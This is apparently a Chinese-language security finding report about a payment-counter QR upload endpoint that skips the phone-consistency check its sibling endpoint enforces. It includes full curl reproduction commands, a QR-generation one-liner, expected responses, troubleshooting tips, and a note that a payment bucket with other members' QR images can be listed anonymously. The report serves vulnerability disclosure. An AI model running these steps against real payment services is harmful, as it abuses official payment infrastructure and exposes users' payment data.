# 柜台 payment/uploadQRCode：合规闸只校验「可解码 + 支付宝收款 URI」，绕过手机一致性闸

## 一、一句话结论

`POST /api/counter/front/payment/uploadQRCode` 在 `type=3` 时只校验：
1. 上传内容**能被解码成二维码**；
2. 解码结果**是支付宝收款 URI**。

满足即返回 `code:0`，把图片**真实托管到官方支付桶**（匿名可下载，md5 与上传件逐字节一致），
并回显解码出的收款地址。**全程不需要手机号一致性**——
同 token、同头组下姊妹端点 `paymentAddOrUpdate` 恒被 `code:99999`
「当前手机号与已绑定支付信息手机号不一致」拦住，安全控制只在其中一个端点生效。

边界：写后回读 `paymentList`，条目 id 集合与全字段**零变化** ⇒ 未替换既有收款落点，
资金重定向**未成立**（故定 medium 而非 high）。

## 二、前置条件

1. 一枚自造会员账号的 JWT（注册即可）。
2. 用该 JWT 调跳转接口换柜台访问链接，取出 `accessToken` 并**只 unquote 一次**
   （双重解码恒返 6102）。
3. 一张可解码的支付宝收款 URI 二维码 PNG（内容任意，只要格式对）。
4. 固定头族：`Authorization: Bearer <token>` / `Merchant: <mchId>` /
   `MemberId: <memberId>` / `WalletMemberId: <walletMemberId>` / `Origin` + `Referer`。

## 三、复现

```bash
B=https://<counter-host>
# 0) 基线：记录既有条目 id，用于写后 diff
curl -sS --noproxy '*' \
  "$B/api/counter/front/payment/paymentList?mchId=<mch>&memberId=<mid>&walletMemberId=<wid>" \
  -H "Authorization: Bearer $TOK" -H 'Merchant: <mch>' -H 'MemberId: <mid>' \
  -H 'WalletMemberId: <wid>' -H "Origin: $B" -o list_before.json -w '[%{http_code} %{size_download}]\n'
# → 200 / 2624B / {"code":0,"msg":"成功","data":[5 条 tradeType=7]} 

# 1) 造一张「可解码 + 支付宝收款 URI」二维码
python3 -c 'import qrcode;qrcode.make("https://qr.alipay.com/zzprobe00000000000000000001").save("qr_alipay_A.png")'

# 2) 决定性一发（注意：没有任何 phoneNo / smsCode 字段）
curl -sS --noproxy '*' -X POST \
  "$B/api/counter/front/payment/uploadQRCode?mchId=<mch>&memberId=<mid>&walletMemberId=<wid>" \
  -H "Authorization: Bearer $TOK" -H 'Merchant: <mch>' -H 'MemberId: <mid>' \
  -H 'WalletMemberId: <wid>' -H "Origin: $B" \
  -F 'type=3' -F 'file=@qr_alipay_A.png;type=image/png'
# → 200 / 238B
#   {"code":0,"msg":"操作成功","data":{
#     "qrCodeUrl":"https://<official-pay-bucket>/zj-prod-pay/counter/qrCode/2026-11-10/xxxx.png",
#     "qrCodeAddr":"https://qr.alipay.com/zzprobe00000000000000000001",
#     "amount":0,"accountNo":""}}

# 3) 写后回读：确认零变化（边界，别夸大）
curl -sS --noproxy '*' ".../paymentList?..." -o list_after.json
# new=[]  gone=[]  ⇒ 未新增条目、未替换落点

# 4) 托管件匿名可下载且字节一致
curl -sS --noproxy '*' -o got.png "<qrCodeUrl>"
md5sum got.png qr_alipay_A.png      # 两个 md5 相同

# 5) 闸语义三态对照
#    a) 不带 type                              → {"code":99999,"msg":"请求参数 'type' 缺失，请提供该参数。"}
#    b) type=3 + 支付宝二维码                   → {"code":0,"msg":"操作成功"}      ← 命中
#    c) type=3 + 可解码但内容为任意文本的二维码   → {"code":6221,"msg":"上传二维码不合规"}
```

## 四、判据

| 观测 | 含义 |
|---|---|
| `type=3` + 支付宝二维码 → `code:0` | 闸门被完全接受（核心） |
| 可解码但非支付宝 URI → `code:6221` | 6221 = **内容格式闸**，不是「拒绝合成图」 |
| 不带 type → `code:99999` 缺参 | type 是服务端强制参数 |
| 返回 `qrCodeAddr` 是我方构造的 URI | 服务端真的解码并把内容回显 |
| `qrCodeUrl` 匿名 GET 200 且 md5 一致 | 真落盘到官方支付域，不是假回显 |
| `paymentList` 零变化 | **未**替换既有收款落点 ⇒ 资金重定向未成立 |
| 姊妹端点 `paymentAddOrUpdate` → `code:99999` | 手机一致性闸只在该端点生效（控制不一致） |

## 五、影响与边界

- 任意持令牌会员可向**平台官方支付域名**写入自控图片（品牌域内容托管）。
- 上传路径可匿名下载；同桶 `counter/qrCode/` 前缀可匿名 `ListBucketResult` 列举
  （实测 200 / 6101B / `IsTruncated=true`，当日前缀下数百个 jpg，`LastModified` 含本轮前数分钟），
  说明该前缀正被真实会员持续写入 —— 若确为会员收款码，则构成「支付凭证目录匿名可枚举」的独立高危面。
- **未成立**：既有条目未被替换、未新增条目 ⇒ 不能声称"可把平台收款改成自己的"。
- 若某版本把 uploadQRCode 的结果写入实际收款落点，则直接升级为 high（资金流入攻击者账户）。

## 六、失败时的常见原因

1. token 被 **unquote 两次** → 恒返 `code:6102`，只能解一次。
2. 缺 `Merchant` / `MemberId` / `WalletMemberId` 任一请求头 → 401 或参数错误。
3. 二维码不可解码（如手绘/模糊）→ `code:6221`，不要误判成"端点拒绝"。
4. 二维码内容不是支付宝收款 URI（任意文本/微信码/普通 URL）→ 同样 `code:6221`。
5. 忘了 `type` 字段 → `code:99999`「请求参数 'type' 缺失」。
6. 走主站前端域名而不是柜台后端域名 → SPA 兜底 200 HTML。